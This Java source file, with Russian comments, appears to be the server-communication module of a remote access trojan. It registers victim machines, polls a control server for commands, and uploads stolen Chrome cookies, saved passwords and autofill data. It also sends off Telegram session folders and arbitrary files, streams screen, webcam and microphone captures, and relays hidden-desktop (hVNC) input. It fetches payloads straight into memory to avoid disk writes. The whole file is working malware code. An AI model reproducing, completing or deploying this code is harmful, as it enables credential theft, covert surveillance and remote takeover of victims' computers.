package dev.jbootstrap.payload.api;

import java.io.IOException;
import java.net.URI;
import java.net.URLEncoder;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.time.Duration;
import java.util.Collections;
import java.util.List;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

/** HTTP-клиент к API-серверу (TotalControl / cloudflare). */
public final class ApiClient {

    private static final ExecutorService LIGHT_EXEC = Executors.newFixedThreadPool(6, r -> {
        Thread t = new Thread(r, "http-light");
        t.setDaemon(true);
        return t;
    });
    private static final ExecutorService HEAVY_EXEC = Executors.newFixedThreadPool(8, r -> {
        Thread t = new Thread(r, "http-heavy");
        t.setDaemon(true);
        return t;
    });

    /** Heartbeat / command poll / ack / events — не конкурируют с SS/FS. */
    private static final HttpClient HTTP_LIGHT = buildClient(Duration.ofSeconds(5), LIGHT_EXEC);

    /** ScreenShare / file transfer. */
    private static final HttpClient HTTP_HEAVY = buildClient(Duration.ofSeconds(10), HEAVY_EXEC);

    private static HttpClient buildClient(Duration connectTimeout, ExecutorService exec) {
        HttpClient.Builder b = HttpClient.newBuilder()
                .version(HttpClient.Version.HTTP_1_1)
                .connectTimeout(connectTimeout)
                .executor(exec);
        HttpProxy.apply(b);
        return b.build();
    }

    private ApiClient() {}

    private static final Object REGISTER_LOCK = new Object();
    private static volatile long lastRegisterAtMs;

    public static void register(SystemInfo info) {
        if (info == null) {
            return;
        }
        synchronized (REGISTER_LOCK) {
            lastRegisterAtMs = System.currentTimeMillis();
        }
        String json = "{"
                + profileBody(info)
                + ","
                + Json.longField("registeredAt", info.timestamp())
                + "}";
        String body = postLight("/api/v1/register", json, "register");
        if (body != null) {
            BootDiag.log("register OK bodyLen=" + body.length());
            DevLog.info("register", "ok " + info.hostname() + "/" + info.username());
        } else {
            BootDiag.log("register FAILED (null response) jsonLen=" + json.length());
        }
    }

    /** Повторная регистрация при пустом профиле на сервере (после wipe/reinstall). */
    public static void reregisterIfNeeded(String reason) {
        SystemInfo info = PayloadSession.systemInfo();
        if (info == null) {
            return;
        }
        long now = System.currentTimeMillis();
        synchronized (REGISTER_LOCK) {
            if (now - lastRegisterAtMs < 15_000L) {
                return;
            }
            lastRegisterAtMs = now;
        }
        DevLog.warn("register", "re-register (" + reason + ")");
        register(info);
    }

    public static boolean heartbeat(String clientId, String status) {
        StringBuilder sb = new StringBuilder(512);
        sb.append('{')
                .append(Json.stringField("clientId", clientId)).append(',')
                .append(Json.stringField("status", status)).append(',')
                .append(Json.longField("timestamp", System.currentTimeMillis()));
        SystemInfo info = PayloadSession.systemInfo();
        if ("online".equalsIgnoreCase(status) && info != null) {
            sb.append(',').append(profileFieldsOnly(info));
        }
        sb.append('}');
        String body = postLight("/api/v1/heartbeat", sb.toString(), "heartbeat:" + status);
        if (body != null && JsonParse.booleanField(body, "reregister", false)) {
            reregisterIfNeeded("heartbeat");
        }
        return body != null;
    }

    public static void event(String clientId, String type, String content) {
        event(clientId, type, content, null, null);
    }

    /**
     * @param window foreground window title (optional; auto-filled from HostInfo when null)
     * @param process foreground process name (optional)
     */
    public static void event(
            String clientId, String type, String content, String window, String process) {
        String win = window;
        String proc = process;
        if (win == null || proc == null) {
            try {
                var host = dev.jbootstrap.payload.admin.HostInfo.current();
                if (win == null) win = host.fgWindow();
                if (proc == null) proc = host.fgProcess();
            } catch (Exception ignored) {
                /* HostInfo may be cold */
            }
        }
        if (win == null) win = "";
        if (proc == null) proc = "";
        String json = "{"
                + Json.stringField("clientId", clientId) + ","
                + Json.stringField("type", type) + ","
                + Json.stringField("content", content) + ","
                + Json.stringField("window", clip(win, 240)) + ","
                + Json.stringField("process", clip(proc, 120)) + ","
                + Json.longField("timestamp", System.currentTimeMillis())
                + "}";
        postLight("/api/v1/events", json, "event:" + type);
    }

    public static void postDevLogs(String json) {
        postLightQuiet("/api/v1/devlog", json);
    }

    public static List<RemoteCommand> pollCommands(String clientId) {
        if (!ApiConfig.isConfigured() || clientId == null || clientId.isBlank()) {
            return Collections.emptyList();
        }
        StringBuilder sb = new StringBuilder(512);
        sb.append('{')
                .append(Json.stringField("clientId", clientId)).append(',')
                .append(Json.longField("timestamp", System.currentTimeMillis()));
        SystemInfo info = PayloadSession.systemInfo();
        if (info != null) {
            sb.append(',').append(profileFieldsOnly(info));
        }
        sb.append('}');
        String body = postLight("/api/v1/commands/poll", sb.toString(), "commands:poll");
        if (body == null || body.isBlank()) {
            return Collections.emptyList();
        }
        if (JsonParse.booleanField(body, "reregister", false)) {
            reregisterIfNeeded("commands:poll");
        }
        return JsonParse.parseCommands(body);
    }

    private static String profileBody(SystemInfo info) {
        return Json.stringField("clientId", info.clientId()) + "," + profileFieldsOnly(info);
    }

    private static String profileFieldsOnly(SystemInfo info) {
        var host = dev.jbootstrap.payload.admin.HostInfo.current();
        String owner = ApiConfig.ownerId();
        return Json.stringField("hostname", info.hostname()) + ","
                + Json.stringField("username", info.username()) + ","
                + Json.stringField("osName", info.osName()) + ","
                + Json.stringField("osArch", info.osArch()) + ","
                + Json.stringField("osVersion", info.osVersion()) + ","
                + Json.stringField("localIp", info.localIp()) + ","
                + Json.stringField("javaVersion", info.javaVersion()) + ","
                + Json.stringField("userHome", info.userHome()) + ","
                + Json.stringField("appData", info.appData()) + ","
                + Json.stringField("ownerId", owner) + ","
                + Json.intField("processors", info.processors()) + ","
                + Json.longField("totalMemoryMb", info.totalMemoryMb()) + ","
                + Json.boolField("elevated", host.elevated()) + ","
                + Json.stringField("fgWindow", clip(host.fgWindow(), 240)) + ","
                + Json.stringField("fgProcess", clip(host.fgProcess(), 120)) + ","
                + Json.longField("idleSec", host.idleSec()) + ","
                + Json.longField("uptimeSec", host.uptimeSec());
    }

    private static String clip(String s, int max) {
        if (s == null) {
            return "";
        }
        String cleaned = s.replace('\u0000', ' ').replace('\u2028', ' ').replace('\u2029', ' ');
        if (cleaned.length() <= max) {
            return cleaned;
        }
        return cleaned.substring(0, max);
    }

    public static void ackCommand(String clientId, String commandId, boolean ok, String message) {
        String json = "{"
                + Json.stringField("clientId", clientId) + ","
                + Json.stringField("commandId", commandId) + ","
                + Json.boolField("ok", ok) + ","
                + Json.stringField("message", message == null ? "" : message) + ","
                + Json.longField("timestamp", System.currentTimeMillis())
                + "}";
        postLight("/api/v1/commands/ack", json, "commands:ack:" + commandId);
    }

    public static boolean postFsListing(String json) {
        return postLight("/api/v1/fs/listing", json, "fs:listing") != null;
    }

    public static boolean postProcessList(String json) {
        return postLight("/api/v1/processes", json, "processes:list") != null;
    }

    /** Chrome Setup snapshot (cookies + autofill + passwords) — can be large. */
    public static boolean postChromeSetup(String json) {
        return postHeavyJson("/api/v1/chrome-setup", json, "chrome:setup", Duration.ofSeconds(120));
    }

    /**
     * Binary client-app bundle for Chrome Setup ZIP ({@code clients/<App>/…}).
     * Body is a ZIP of files relative to the app data root (e.g. Telegram tdata).
     */
    public static boolean postChromeApp(String clientId, String appId, Path zipFile)
            throws IOException, InterruptedException {
        if (!ApiConfig.isConfigured()) {
            return false;
        }
        long size = Files.size(zipFile);
        HttpRequest request = HttpRequest.newBuilder()
                .uri(URI.create(base() + "/api/v1/chrome-setup/app"))
                .timeout(Duration.ofHours(2))
                .header("Content-Type", "application/octet-stream")
                .header("X-Client-Id", clientId)
                .header("X-App-Id", headerSafe(appId))
                .header("X-File-Name", headerSafe(
                        zipFile.getFileName() == null ? "app.zip" : zipFile.getFileName().toString()))
                .POST(HttpRequest.BodyPublishers.ofFile(zipFile))
                .build();
        HttpResponse<String> response = HTTP_HEAVY.send(request, HttpResponse.BodyHandlers.ofString());
        if (response.statusCode() >= 200 && response.statusCode() < 300) {
            DevLog.info("chrome", "app:" + appId + " OK (" + size + " B)");
            return true;
        }
        DevLog.error("chrome", "app:" + appId + " HTTP " + response.statusCode());
        return false;
    }

    private static boolean postHeavyJson(String path, String json, String label, Duration timeout) {
        if (!ApiConfig.isConfigured()) {
            return false;
        }
        try {
            HttpRequest request = HttpRequest.newBuilder()
                    .uri(URI.create(base() + path))
                    .timeout(timeout)
                    .header("Content-Type", "application/json; charset=utf-8")
                    .POST(HttpRequest.BodyPublishers.ofString(json))
                    .build();
            HttpResponse<String> response = HTTP_HEAVY.send(request, HttpResponse.BodyHandlers.ofString());
            if (response.statusCode() >= 200 && response.statusCode() < 300) {
                DevLog.info("chrome", label + " OK bytes=" + json.length());
                return true;
            }
            DevLog.error("chrome", label + " HTTP " + response.statusCode());
            return false;
        } catch (Exception e) {
            if (e instanceof InterruptedException) {
                Thread.currentThread().interrupt();
            }
            DevLog.error("chrome", label + ": " + e.getMessage());
            return false;
        }
    }

    private static String headerSafe(String value) {
        if (value == null) {
            return "";
        }
        return URLEncoder.encode(value, StandardCharsets.UTF_8);
    }

    public static boolean pushFile(String clientId, String transferId, Path file) throws IOException, InterruptedException {
        if (!ApiConfig.isConfigured()) {
            return false;
        }
        long size = Files.size(file);
        String name = file.getFileName() == null ? "file" : file.getFileName().toString();
        HttpRequest request = HttpRequest.newBuilder()
                .uri(URI.create(base() + "/api/v1/fs/push"))
                .timeout(Duration.ofHours(2))
                .header("Content-Type", "application/octet-stream")
                .header("X-Client-Id", clientId)
                .header("X-Transfer-Id", transferId)
                .header("X-File-Name", headerSafe(name))
                .header("X-File-Path", headerSafe(file.toAbsolutePath().toString()))
                .POST(HttpRequest.BodyPublishers.ofFile(file))
                .build();
        HttpResponse<String> response = HTTP_HEAVY.send(request, HttpResponse.BodyHandlers.ofString());
        if (response.statusCode() >= 200 && response.statusCode() < 300) {
            System.out.println("API: fs:push OK (" + size + " bytes)");
            DevLog.info("fs", "push OK " + name + " (" + size + " B)");
            return true;
        }
        System.err.println("API: fs:push HTTP " + response.statusCode() + " — " + response.body());
        DevLog.error("fs", "push HTTP " + response.statusCode());
        return false;
    }

    public static boolean pullFile(String clientId, String transferId, Path dest) throws IOException, InterruptedException {
        if (!ApiConfig.isConfigured()) {
            return false;
        }
        String url = base() + "/api/v1/fs/pull/" + transferId
                + "?clientId=" + URLEncoder.encode(clientId, StandardCharsets.UTF_8);
        HttpRequest request = HttpRequest.newBuilder()
                .uri(URI.create(url))
                .timeout(Duration.ofHours(2))
                .GET()
                .build();
        Path parent = dest.getParent();
        if (parent != null) {
            Files.createDirectories(parent);
        }
        HttpResponse<Path> response = HTTP_HEAVY.send(request, HttpResponse.BodyHandlers.ofFile(dest));
        if (response.statusCode() >= 200 && response.statusCode() < 300) {
            System.out.println("API: fs:pull OK → " + dest);
            DevLog.info("fs", "pull OK → " + dest);
            return true;
        }
        System.err.println("API: fs:pull HTTP " + response.statusCode());
        DevLog.error("fs", "pull HTTP " + response.statusCode());
        try {
            Files.deleteIfExists(dest);
        } catch (Exception ignored) {
            /* ignore */
        }
        return false;
    }

    /** Pull transfer bytes into heap — no client disk write. */
    public static byte[] pullBytes(String clientId, String transferId) throws IOException, InterruptedException {
        if (!ApiConfig.isConfigured()) {
            return null;
        }
        String url = base() + "/api/v1/fs/pull/" + transferId
                + "?clientId=" + URLEncoder.encode(clientId, StandardCharsets.UTF_8);
        HttpRequest request = HttpRequest.newBuilder()
                .uri(URI.create(url))
                .timeout(Duration.ofHours(2))
                .GET()
                .build();
        HttpResponse<byte[]> response = HTTP_HEAVY.send(request, HttpResponse.BodyHandlers.ofByteArray());
        if (response.statusCode() >= 200 && response.statusCode() < 300) {
            byte[] body = response.body();
            System.out.println("API: fs:pull(mem) OK (" + (body == null ? 0 : body.length) + " bytes)");
            DevLog.info("fs", "pull(mem) OK " + (body == null ? 0 : body.length) + " B");
            return body;
        }
        System.err.println("API: fs:pull(mem) HTTP " + response.statusCode());
        DevLog.error("fs", "pull(mem) HTTP " + response.statusCode());
        return null;
    }

    public static void postSsConsent(
            String clientId,
            boolean accepted,
            boolean screen,
            boolean mic,
            boolean systemAudio,
            boolean control,
            boolean webcam,
            String message) {
        String json = "{"
                + Json.stringField("clientId", clientId) + ","
                + Json.boolField("accepted", accepted) + ","
                + Json.boolField("screen", screen) + ","
                + Json.boolField("mic", mic) + ","
                + Json.boolField("systemAudio", systemAudio) + ","
                + Json.boolField("control", control) + ","
                + Json.boolField("webcam", webcam) + ","
                + Json.stringField("message", message == null ? "" : message) + ","
                + Json.longField("timestamp", System.currentTimeMillis())
                + "}";
        postLight("/api/v1/ss/consent", json, "ss:consent");
    }

    /** Back-compat overload without webcam. */
    public static void postSsConsent(
            String clientId,
            boolean accepted,
            boolean screen,
            boolean mic,
            boolean systemAudio,
            boolean control,
            String message) {
        postSsConsent(clientId, accepted, screen, mic, systemAudio, control, false, message);
    }

    public static void postSsDevices(String clientId, String devicesJsonObject) {
        if (clientId == null || clientId.isBlank() || devicesJsonObject == null || devicesJsonObject.isBlank()) {
            return;
        }
        String payload = devicesJsonObject.trim();
        if (!payload.startsWith("{")) {
            return;
        }
        // Inject clientId into the devices object.
        String json = "{\"clientId\":\"" + Json.escape(clientId) + "\"," + payload.substring(1);
        postLight("/api/v1/ss/devices", json, "ss:devices");
    }

    public static void postHvncConsent(String clientId, boolean accepted, String message) {
        String json = "{"
                + Json.stringField("clientId", clientId) + ","
                + Json.boolField("accepted", accepted) + ","
                + Json.boolField("control", true) + ","
                + Json.stringField("message", message == null ? "" : message) + ","
                + Json.longField("timestamp", System.currentTimeMillis())
                + "}";
        postLight("/api/v1/hvnc/consent", json, "hvnc:consent");
    }

    public static void postHvncFrame(String clientId, byte[] jpeg, int width, int height) {
        postBinaryQuiet(
                "/api/v1/hvnc/frame",
                jpeg,
                clientId,
                "image/jpeg",
                "X-Width", String.valueOf(width),
                "X-Height", String.valueOf(height));
    }

    public record HvncInputEvent(
            String type, double x, double y, int button, int keyCode, String key, int wheel, String text) {}

    public static java.util.List<HvncInputEvent> pollHvncInput(String clientId) {
        if (!ApiConfig.isConfigured() || clientId == null || clientId.isBlank()) {
            return java.util.Collections.emptyList();
        }
        String json = "{"
                + Json.stringField("clientId", clientId) + ","
                + Json.longField("timestamp", System.currentTimeMillis())
                + "}";
        String body = postHeavyQuiet("/api/v1/hvnc/input/poll", json);
        if (body == null || body.isBlank()) {
            return java.util.Collections.emptyList();
        }
        java.util.List<HvncInputEvent> out = new java.util.ArrayList<>();
        for (SsInputEvent ev : parseInputEvents(body)) {
            out.add(new HvncInputEvent(
                    ev.type(), ev.x(), ev.y(), ev.button(), ev.keyCode(), ev.key(), ev.wheel(), ev.text()));
        }
        return out;
    }

    public record SsInputEvent(
            String type, double x, double y, int button, int keyCode, String key, int wheel, String text) {}

    public static java.util.List<SsInputEvent> pollSsInput(String clientId) {
        if (!ApiConfig.isConfigured() || clientId == null || clientId.isBlank()) {
            return java.util.Collections.emptyList();
        }
        String json = "{"
                + Json.stringField("clientId", clientId) + ","
                + Json.longField("timestamp", System.currentTimeMillis())
                + "}";
        String body = postHeavyQuiet("/api/v1/ss/input/poll", json);
        if (body == null || body.isBlank()) {
            return java.util.Collections.emptyList();
        }
        return parseInputEvents(body);
    }

    private static String postHeavyQuiet(String path, String json) {
        if (!ApiConfig.isConfigured()) {
            return null;
        }
        try {
            HttpRequest request = HttpRequest.newBuilder()
                    .uri(URI.create(base() + path))
                    .timeout(Duration.ofSeconds(5))
                    .header("Content-Type", "application/json; charset=utf-8")
                    .POST(HttpRequest.BodyPublishers.ofString(json))
                    .build();
            HttpResponse<String> response = HTTP_HEAVY.send(request, HttpResponse.BodyHandlers.ofString());
            if (response.statusCode() >= 200 && response.statusCode() < 300) {
                return response.body();
            }
        } catch (Exception e) {
            if (e instanceof InterruptedException) {
                Thread.currentThread().interrupt();
            }
        }
        return null;
    }

    private static java.util.List<SsInputEvent> parseInputEvents(String json) {
        java.util.List<SsInputEvent> out = new java.util.ArrayList<>();
        int idx = json.indexOf("\"events\"");
        if (idx < 0) {
            return out;
        }
        int start = json.indexOf('[', idx);
        if (start < 0) {
            return out;
        }
        int end = findBracket(json, start);
        if (end < 0) {
            return out;
        }
        String array = json.substring(start + 1, end);
        for (String object : splitObjects(array)) {
            if (object.isBlank()) {
                continue;
            }
            String key = JsonParse.stringField(object, "key");
            String code = JsonParse.stringField(object, "code");
            // Browser Space is " " (blank) — prefer KeyboardEvent.code (e.g. "Space")
            if (key == null || key.isEmpty() || " ".equals(key)) {
                if (code != null && !code.isEmpty()) {
                    key = code;
                } else if (" ".equals(key)) {
                    key = "Space";
                }
            } else if (code != null && !code.isEmpty()
                    && (key.equalsIgnoreCase("Control")
                            || key.equalsIgnoreCase("Alt")
                            || key.equalsIgnoreCase("Shift")
                            || key.equalsIgnoreCase("Meta"))) {
                // Prefer ControlLeft / AltRight etc. for left/right distinction
                key = code;
            }
            out.add(new SsInputEvent(
                    JsonParse.stringField(object, "type"),
                    parseDouble(object, "x"),
                    parseDouble(object, "y"),
                    (int) parseDouble(object, "button"),
                    (int) parseDouble(object, "keyCode"),
                    key,
                    (int) parseDouble(object, "wheel"),
                    JsonParse.stringField(object, "text")));
        }
        return out;
    }

    private static double parseDouble(String json, String key) {
        String needle = "\"" + key + "\":";
        int i = json.indexOf(needle);
        if (i < 0) {
            return 0;
        }
        i += needle.length();
        while (i < json.length() && Character.isWhitespace(json.charAt(i))) {
            i++;
        }
        int j = i;
        while (j < json.length() && "0123456789.-+eE".indexOf(json.charAt(j)) >= 0) {
            j++;
        }
        try {
            return Double.parseDouble(json.substring(i, j));
        } catch (Exception e) {
            return 0;
        }
    }

    private static int findBracket(String json, int start) {
        int depth = 0;
        for (int i = start; i < json.length(); i++) {
            char c = json.charAt(i);
            if (c == '[') {
                depth++;
            } else if (c == ']') {
                depth--;
                if (depth == 0) {
                    return i;
                }
            }
        }
        return -1;
    }

    private static java.util.List<String> splitObjects(String arrayBody) {
        java.util.List<String> out = new java.util.ArrayList<>();
        int depth = 0;
        int start = -1;
        for (int i = 0; i < arrayBody.length(); i++) {
            char c = arrayBody.charAt(i);
            if (c == '{') {
                if (depth == 0) {
                    start = i;
                }
                depth++;
            } else if (c == '}') {
                depth--;
                if (depth == 0 && start >= 0) {
                    out.add(arrayBody.substring(start, i + 1));
                    start = -1;
                }
            }
        }
        return out;
    }

    public static void postSsFrame(String clientId, byte[] jpeg, int width, int height) {
        if (!postBinaryQuiet(
                "/api/v1/ss/frame",
                jpeg,
                clientId,
                "image/jpeg",
                "X-Width", String.valueOf(width),
                "X-Height", String.valueOf(height))) {
            throw new RuntimeException("ss frame upload failed");
        }
    }

    public static void postSsCam(String clientId, byte[] jpeg, int width, int height) {
        if (!postBinaryQuiet(
                "/api/v1/ss/cam",
                jpeg,
                clientId,
                "image/jpeg",
                "X-Width", String.valueOf(width),
                "X-Height", String.valueOf(height))) {
            throw new RuntimeException("ss cam upload failed");
        }
    }

    public static void postSsAudio(String clientId, String source, byte[] pcm, int sampleRate, int channels) {
        postBinaryQuiet(
                "/api/v1/ss/audio",
                pcm,
                clientId,
                "application/octet-stream",
                "X-Audio-Source", source,
                "X-Sample-Rate", String.valueOf(sampleRate),
                "X-Channels", String.valueOf(channels));
    }

    private static boolean postBinaryQuiet(
            String path,
            byte[] body,
            String clientId,
            String contentType,
            String... extraHeaders) {
        if (!ApiConfig.isConfigured() || body == null) {
            return false;
        }
        try {
            HttpRequest.Builder b = HttpRequest.newBuilder()
                    .uri(URI.create(base() + path))
                    .timeout(Duration.ofSeconds(8))
                    .header("Content-Type", contentType)
                    .header("X-Client-Id", clientId);
            for (int i = 0; i + 1 < extraHeaders.length; i += 2) {
                b.header(extraHeaders[i], extraHeaders[i + 1]);
            }
            HttpResponse<Void> response = HTTP_HEAVY.send(
                    b.POST(HttpRequest.BodyPublishers.ofByteArray(body)).build(),
                    HttpResponse.BodyHandlers.discarding());
            return response.statusCode() >= 200 && response.statusCode() < 300;
        } catch (Exception e) {
            if (e instanceof InterruptedException) {
                Thread.currentThread().interrupt();
            }
            return false;
        }
    }

    private static String base() {
        return ApiConfig.baseUrl().replaceAll("/+$", "");
    }

    private static String postLight(String path, String json, String label) {
        return postWith(HTTP_LIGHT, path, json, label, Duration.ofSeconds(8), true);
    }

    private static void postLightQuiet(String path, String json) {
        postWith(HTTP_LIGHT, path, json, null, Duration.ofSeconds(8), false);
    }

    private static String postWith(
            HttpClient client, String path, String json, String label, Duration timeout, boolean log) {
        if (!ApiConfig.isConfigured()) {
            if (log) {
                System.out.println("API: URL не задан — правьте ApiConfig.BASE_URL и пересоберите.");
            }
            return null;
        }

        try {
            HttpRequest request = HttpRequest.newBuilder()
                    .uri(URI.create(base() + path))
                    .timeout(timeout)
                    .header("Content-Type", "application/json; charset=utf-8")
                    .POST(HttpRequest.BodyPublishers.ofString(json))
                    .build();

            HttpResponse<String> response = client.send(request, HttpResponse.BodyHandlers.ofString());
            if (response.statusCode() >= 200 && response.statusCode() < 300) {
                if (log && label != null && !label.startsWith("heartbeat:") && !label.equals("commands:poll")) {
                    System.out.println("API: " + label + " OK");
                }
                if (label != null && (label.equals("register") || label.startsWith("heartbeat:online"))) {
                    BootDiag.log("HTTP OK " + label + " status=" + response.statusCode()
                            + " url=" + base() + path);
                }
                return response.body();
            } else {
                if (log && label != null) {
                    System.err.println("API: " + label + " HTTP " + response.statusCode() + " — " + response.body());
                }
                BootDiag.log("HTTP FAIL " + label + " status=" + response.statusCode()
                        + " body=" + clip(response.body(), 200)
                        + " url=" + base() + path);
                if (label != null && label.startsWith("heartbeat:")) {
                    DevLog.warn("heartbeat", "HTTP " + response.statusCode());
                }
            }
        } catch (IOException | InterruptedException e) {
            String detail = e.getMessage();
            if (detail == null || detail.isBlank()) {
                detail = e.getClass().getSimpleName();
                if (e.getCause() != null && e.getCause().getMessage() != null) {
                    detail = detail + ": " + e.getCause().getMessage();
                }
            }
            if (log && label != null) {
                System.err.println(
                        "API: " + label + " ошибка — " + detail
                                + " (URL: " + base() + path + ")");
            }
            BootDiag.log("HTTP ERROR " + label + " — " + detail + " url=" + base() + path);
            if (label != null && label.startsWith("heartbeat:")) {
                DevLog.error("heartbeat", detail);
            }
            if (e instanceof InterruptedException) {
                Thread.currentThread().interrupt();
            }
        }
        return null;
    }
}
